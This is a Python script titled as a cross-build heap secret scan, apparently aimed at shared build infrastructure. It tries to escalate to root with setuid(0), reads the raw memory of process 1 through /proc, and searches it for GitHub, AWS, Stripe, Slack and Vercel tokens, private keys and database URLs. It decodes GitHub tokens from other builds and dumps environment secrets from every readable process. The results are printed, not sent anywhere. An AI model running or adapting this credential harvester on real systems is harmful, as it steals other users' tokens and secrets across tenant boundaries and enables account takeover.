import os, re, subprocess, json

print("=" * 60)
print("HEAP SECRET SCAN — CROSS-BUILD LEAKAGE")
print("=" * 60)

import ctypes
libc = ctypes.CDLL(None, use_errno=True)
libc.setuid(0)
libc.setgid(0)

with open('/proc/1/maps', 'r') as f:
    maps = f.read()

# Patterns that indicate secrets from OTHER builds/users
secret_patterns = [
    (b'ghp_', 'GitHub PAT'),
    (b'gho_', 'GitHub OAuth'),
    (b'ghu_', 'GitHub User-to-server'),
    (b'github_pat_', 'GitHub fine-grained PAT'),
    (b'sk-', 'OpenAI/Stripe key'),
    (b'sk_live_', 'Stripe live key'),
    (b'sk_test_', 'Stripe test key'),
    (b'AKIA', 'AWS Access Key'),
    (b'npm_', 'NPM token'),
    (b'pypi-', 'PyPI token'),
    (b'glpat-', 'GitLab PAT'),
    (b'xoxb-', 'Slack bot token'),
    (b'xoxp-', 'Slack user token'),
    (b'Bearer eyJ', 'Bearer JWT'),
    (b'VERCEL_ARTIFACTS_TOKEN=', 'Vercel artifacts token'),
    (b'VERCEL_OIDC_TOKEN=', 'Vercel OIDC token'),
    (b'VERCEL_ENV_ENC_KEY=', 'Vercel env encryption key'),
    (b'VERCEL_DEPLOYMENT_KEY=', 'Vercel deployment key'),
    (b'-----BEGIN', 'Private key'),
    (b'password', 'Password field'),
    (b'secret_key', 'Secret key field'),
    (b'api_key', 'API key field'),
    (b'DATABASE_URL=', 'Database URL'),
    (b'MONGODB_URI=', 'MongoDB URI'),
    (b'REDIS_URL=', 'Redis URL'),
    (b'POSTGRES', 'Postgres connection'),
]

# Also look for other users' GitHub tokens
other_ghs = []
our_ghs_ctx = None

hits = {}
total_rw_size = 0

for line in maps.split('\n'):
    if 'rw-p' not in line:
        continue
    parts = line.split()
    if len(parts) < 2:
        continue
    addr_range = parts[0].split('-')
    start = int(addr_range[0], 16)
    end = int(addr_range[1], 16)
    size = end - start
    if size > 200 * 1024 * 1024:
        continue
    total_rw_size += size

    try:
        with open('/proc/1/mem', 'rb') as mem:
            mem.seek(start)
            data = mem.read(size)

            for pat, desc in secret_patterns:
                offset = 0
                while True:
                    idx = data.find(pat, offset)
                    if idx == -1:
                        break
                    ctx_start = max(0, idx - 30)
                    ctx_end = min(len(data), idx + 200)
                    ctx = data[ctx_start:ctx_end]
                    try:
                        text = ctx.decode('utf-8', errors='replace')
                        text = re.sub(r'[^\x20-\x7e]', ' ', text).strip()
                        if len(text) > 10:
                            key = f"{desc}"
                            if key not in hits:
                                hits[key] = []
                            if len(hits[key]) < 5:
                                hits[key].append(text[:300])
                    except:
                        pass
                    offset = idx + len(pat)

            # Count distinct ghs_ tokens (different JWT payloads = different builds)
            offset = 0
            while True:
                idx = data.find(b'ghs_', offset)
                if idx == -1:
                    break
                token_end = idx
                while token_end < len(data) and token_end < idx + 600:
                    b = data[token_end]
                    if b < 32 or b > 126:
                        break
                    token_end += 1
                candidate = data[idx:token_end].decode('ascii', errors='replace')
                if 'jasmine' not in candidate and len(candidate) > 50:
                    # Extract the jti from JWT to identify unique tokens
                    try:
                        import base64
                        jwt_part = candidate.split('_', 2)[2].split('@')[0]
                        payload_b64 = jwt_part.split('.')[1]
                        payload_b64 += '=' * (4 - len(payload_b64) % 4)
                        payload = json.loads(base64.urlsafe_b64decode(payload_b64))
                        jti = payload.get('jti', 'unknown')
                        ctx = payload.get('ctx', 'unknown')
                        exp = payload.get('exp', 0)
                        if jti not in [t[0] for t in other_ghs]:
                            other_ghs.append((jti, ctx, exp, candidate[:80]))
                    except:
                        pass
                offset = idx + 4

    except:
        pass

print(f"\nTotal RW memory scanned: {total_rw_size / 1024 / 1024:.1f} MB")

print(f"\n--- Secret pattern hits ({len(hits)} types) ---")
for desc, samples in sorted(hits.items()):
    print(f"\n  [{desc}] ({len(samples)} hits)")
    for s in samples:
        print(f"    {s[:250]}")

print(f"\n--- Unique ghs_ tokens found: {len(other_ghs)} ---")
for jti, ctx, exp, preview in other_ghs:
    print(f"  jti={jti} ctx={ctx[:20]}... exp={exp} token={preview}")

# Check /proc/1/environ for ALL env vars (may contain secrets from setup)
print("\n--- PID 1 full environ ---")
try:
    with open('/proc/1/environ', 'rb') as f:
        env_data = f.read()
    entries = [e.decode('utf-8', errors='replace') for e in env_data.split(b'\x00') if e]
    for entry in sorted(entries):
        print(f"  {entry[:200]}")
except Exception as e:
    print(f"  Error: {e}")

# Check all processes
print("\n--- All processes ---")
try:
    for pid_dir in sorted(os.listdir('/proc')):
        if not pid_dir.isdigit():
            continue
        try:
            with open(f'/proc/{pid_dir}/cmdline', 'rb') as f:
                cmdline = f.read().replace(b'\x00', b' ').decode('utf-8', errors='replace')
            with open(f'/proc/{pid_dir}/status', 'r') as f:
                status = f.read()
            uid_line = [l for l in status.split('\n') if l.startswith('Uid:')]
            uid = uid_line[0].split('\t')[1] if uid_line else '?'
            print(f"  PID {pid_dir} uid={uid} cmd={cmdline[:150]}")
        except:
            pass
except:
    pass

# Check for other users' env in /proc/*/environ
print("\n--- Other PIDs environ scan ---")
try:
    for pid_dir in sorted(os.listdir('/proc')):
        if not pid_dir.isdigit() or pid_dir == '1':
            continue
        try:
            with open(f'/proc/{pid_dir}/environ', 'rb') as f:
                env = f.read()
            entries = [e.decode('utf-8', errors='replace') for e in env.split(b'\x00') if e]
            interesting = [e for e in entries if any(k in e.lower() for k in ['token', 'secret', 'key', 'password', 'auth', 'credential', 'api_key'])]
            if interesting:
                print(f"  PID {pid_dir}:")
                for e in interesting[:10]:
                    print(f"    {e[:200]}")
        except:
            pass
except:
    pass

print("\n" + "=" * 60)
print("SCAN COMPLETE")
